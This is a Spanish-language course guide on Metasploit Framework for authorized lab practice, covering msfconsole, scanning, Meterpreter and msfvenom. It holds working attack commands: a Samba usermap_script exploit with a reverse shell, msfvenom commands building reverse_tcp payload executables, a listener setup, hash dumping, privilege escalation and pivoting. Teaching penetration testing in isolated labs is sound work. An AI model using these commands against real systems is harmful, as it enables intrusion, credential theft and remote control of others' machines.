# Guía de uso de Metasploit Framework

> Documento de referencia para prácticas de **Seguridad de Sistemas Informáticos**.
> Pensado para usar Metasploit en un **laboratorio controlado y con autorización**.

---

## ⚠️ Marco de uso legal y ético

Metasploit es una herramienta de pentesting. **Solo debe usarse sobre sistemas propios o sobre sistemas para los que tengas autorización explícita y por escrito.** Lanzar exploits contra máquinas de terceros sin permiso es un delito en la mayoría de jurisdicciones (en España, arts. 197 bis y 264 del Código Penal).

Para practicar legalmente:
- Monta tus propias VMs en una red aislada (host-only / NAT interna, **sin salida a Internet**).
- Usa máquinas vulnerables de laboratorio: **Metasploitable 2/3**, VulnHub, laboratorios de HackTheBox / TryHackMe.
- Nunca mezcles la red de prácticas con tu red doméstica o la de la universidad.

---

## 1. ¿Qué es Metasploit?

Metasploit Framework es un marco de trabajo open source (mantenido por la comunidad y Rapid7) para desarrollar, probar y ejecutar código de verificación de vulnerabilidades. Se describe como *"the world's most used penetration testing framework"*.

**Ediciones:**
- **Metasploit Framework** — open source, gratuito, línea de comandos. Es el que usarás en prácticas.
- **Metasploit Pro** — versión comercial con GUI, informes y automatización.

**Fase del pentest que cubre:** sobre todo **explotación** y **post-explotación**, aunque también incluye módulos de reconocimiento y escaneo.

---

## 2. Arquitectura y conceptos clave

| Concepto | Qué es |
|----------|--------|
| **Módulo** | Unidad de código reutilizable. Es la pieza central de Metasploit. |
| **Exploit** | Módulo que aprovecha una vulnerabilidad concreta para conseguir acceso. |
| **Payload** | Código que se ejecuta en el objetivo tras explotar (ej. una shell o Meterpreter). |
| **Auxiliary** | Módulos que no explotan: escáneres, fuzzers, sniffers, fuerza bruta, etc. |
| **Post** | Módulos de post-explotación (recolectar info, escalar privilegios, pivotar). |
| **Encoder** | Codifica el payload para evadir detección o caracteres prohibidos. |
| **Nops** | Generadores de instrucciones NOP para estabilizar payloads. |
| **Listener / handler** | Proceso que espera la conexión entrante de un payload. |

**Tipos de payload:**
- **Singles** — autocontenidos, hacen una sola cosa.
- **Stagers + Stages** — un *stager* pequeño abre la conexión y descarga el *stage* (payload completo). Ej. `meterpreter/reverse_tcp`.

**Bind vs Reverse:**
- **bind_tcp** — el objetivo abre un puerto y tú te conectas a él.
- **reverse_tcp** — el objetivo se conecta de vuelta a ti (mejor contra NAT/firewalls salientes).

---

## 3. Componentes del Framework

- **msfconsole** — la interfaz principal (consola interactiva).
- **msfvenom** — generador de payloads y encoders (standalone).
- **msfdb** — gestión de la base de datos PostgreSQL (guarda hosts, servicios, loot, etc.).
- **Meterpreter** — payload avanzado que vive en memoria y ofrece una sesión potente de post-explotación.

---

## 4. Instalación rápida

**Kali Linux:** ya viene preinstalado.

**Otras distros (instalador de Rapid7):**
```bash
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall
chmod 755 msfinstall
./msfinstall
```

**Inicializar la base de datos (recomendado):**
```bash
sudo msfdb init
msfconsole
# dentro de la consola:
db_status        # debe decir "connected"
```

---

## 5. Primeros pasos en msfconsole

```bash
msfconsole            # arrancar
msfconsole -q         # arrancar sin banner
```

Comandos básicos de navegación:

```text
help                      # ayuda general
version                   # versión del framework
search type:exploit smb   # buscar módulos
info <módulo>             # detalles de un módulo
use <ruta/del/módulo>     # seleccionar un módulo
back                      # salir del módulo actual
show options              # ver parámetros del módulo
show payloads             # payloads compatibles
show targets              # plataformas objetivo soportadas
set RHOSTS 10.0.0.5       # fijar un parámetro
setg RHOSTS 10.0.0.5      # fijarlo globalmente (persiste entre módulos)
unset RHOSTS              # borrar un parámetro
run / exploit             # lanzar el módulo
```

**Buscar de forma precisa** con filtros:
```text
search cve:2017 name:eternalblue
search type:auxiliary platform:windows
search rank:excellent type:exploit
```

---

## 6. Flujo de trabajo típico de un pentest

```
1. Reconocimiento  →  2. Escaneo  →  3. Selección de exploit
       ↓                                      ↓
6. Documentación ← 5. Post-explotación ← 4. Explotación + payload
```

### 6.1 Reconocimiento y escaneo

Integración con Nmap desde la consola (guarda resultados en la BBDD):
```text
db_nmap -sV -sC 10.0.0.0/24
hosts            # ver hosts descubiertos
services         # ver servicios/puertos
vulns            # vulnerabilidades asociadas
```

Módulos auxiliary de escaneo:
```text
use auxiliary/scanner/portscan/tcp
use auxiliary/scanner/smb/smb_version
use auxiliary/scanner/http/http_version
```

### 6.2 Explotación (ejemplo didáctico contra Metasploitable)

```text
msf6 > use exploit/multi/samba/usermap_script
msf6 exploit(...) > show options
msf6 exploit(...) > set RHOSTS 10.0.0.5
msf6 exploit(...) > set PAYLOAD cmd/unix/reverse
msf6 exploit(...) > set LHOST 10.0.0.1      # tu IP (la del atacante)
msf6 exploit(...) > check                   # comprueba si es vulnerable (si el módulo lo soporta)
msf6 exploit(...) > exploit
```

Parámetros habituales:
- **RHOSTS / RPORT** — objetivo y puerto.
- **LHOST / LPORT** — tu máquina y puerto de escucha (para reverse).
- **PAYLOAD** — qué ejecutar tras explotar.

### 6.3 Gestión de sesiones

```text
sessions -l            # listar sesiones activas
sessions -i 1          # interactuar con la sesión 1
background             # mandar la sesión actual a segundo plano (Ctrl+Z)
sessions -k 1          # cerrar la sesión 1
```

---

## 7. Meterpreter (post-explotación)

Una vez tienes una sesión Meterpreter:

```text
sysinfo               # info del sistema
getuid                # usuario actual
getprivs              # privilegios
ps                    # procesos
migrate <PID>         # migrar a otro proceso (estabilidad/sigilo)
hashdump              # volcar hashes (requiere privilegios)
screenshot            # captura de pantalla
download /ruta file   # descargar archivos
upload file /ruta     # subir archivos
shell                 # obtener una shell del sistema
getsystem             # intentar escalar a SYSTEM (Windows)
```

Pivoting (acceder a redes internas a través del host comprometido):
```text
run autoroute -s 10.1.1.0/24
portfwd add -l 3389 -p 3389 -r 10.1.1.5
```

---

## 8. msfvenom (generar payloads)

Sintaxis general:
```bash
msfvenom -p <payload> LHOST=<ip> LPORT=<puerto> -f <formato> -o <salida>
```

Ejemplos:
```bash
# Payload Windows (ejecutable)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o payload.exe

# Payload Linux (ELF)
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o payload.elf

# Listar payloads / formatos / encoders
msfvenom -l payloads
msfvenom -l formats
msfvenom -l encoders
```

**Handler** para recibir la conexión del payload:
```text
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
exploit -j          # -j = en segundo plano (job)
```

---

## 9. Base de datos y workspaces

Organiza cada práctica/objetivo en su propio workspace:
```text
workspace -a practica2      # crear
workspace practica2         # cambiar
workspace -l                # listar
db_export -f xml salida.xml # exportar resultados
loot                        # datos recolectados
creds                       # credenciales capturadas
```

---

## 10. Recursos y scripting

- **Resource scripts** (automatizar secuencias de comandos):
  ```bash
  msfconsole -r mi_script.rc
  ```
  ```text
  # dentro de msfconsole
  makerc /ruta/historial.rc   # guarda los comandos ejecutados como script
  ```
- **Documentación oficial:** https://docs.metasploit.com/
- **Metasploitable** (VMs vulnerables para practicar): incluidas/enlazadas desde metasploit.com
- **Módulos de la comunidad:** repositorio en GitHub de rapid7/metasploit-framework

---

## 11. Chuleta de comandos imprescindibles

| Comando | Acción |
|---------|--------|
| `search <término>` | Buscar módulos |
| `use <módulo>` | Seleccionar módulo |
| `info` | Ver detalles del módulo |
| `show options` | Ver parámetros |
| `set / setg` | Fijar parámetro (local / global) |
| `check` | Comprobar vulnerabilidad sin explotar |
| `run` / `exploit` | Ejecutar |
| `sessions -i <id>` | Entrar en una sesión |
| `background` | Enviar sesión a segundo plano |
| `db_nmap` | Escaneo Nmap integrado |
| `hosts` / `services` | Consultar la BBDD |
| `workspace` | Gestionar espacios de trabajo |
| `exit` | Salir |

---

## 12. Buenas prácticas en prácticas de laboratorio

1. **Snapshots** de las VMs antes de empezar, para revertir con facilidad.
2. **Red aislada** sin salida a Internet.
3. **Documenta todo**: IP, módulo, parámetros, resultado. Es la base del informe de pentest.
4. Usa `check` antes de `exploit` cuando el módulo lo permita.
5. Un objetivo = un workspace.
6. Si un exploit falla, revisa `LHOST`, el tipo de payload (bind vs reverse) y el `RPORT`.

---

*Guía orientada a uso académico y en entornos autorizados. El mal uso de estas herramientas es responsabilidad exclusiva de quien las ejecuta.*
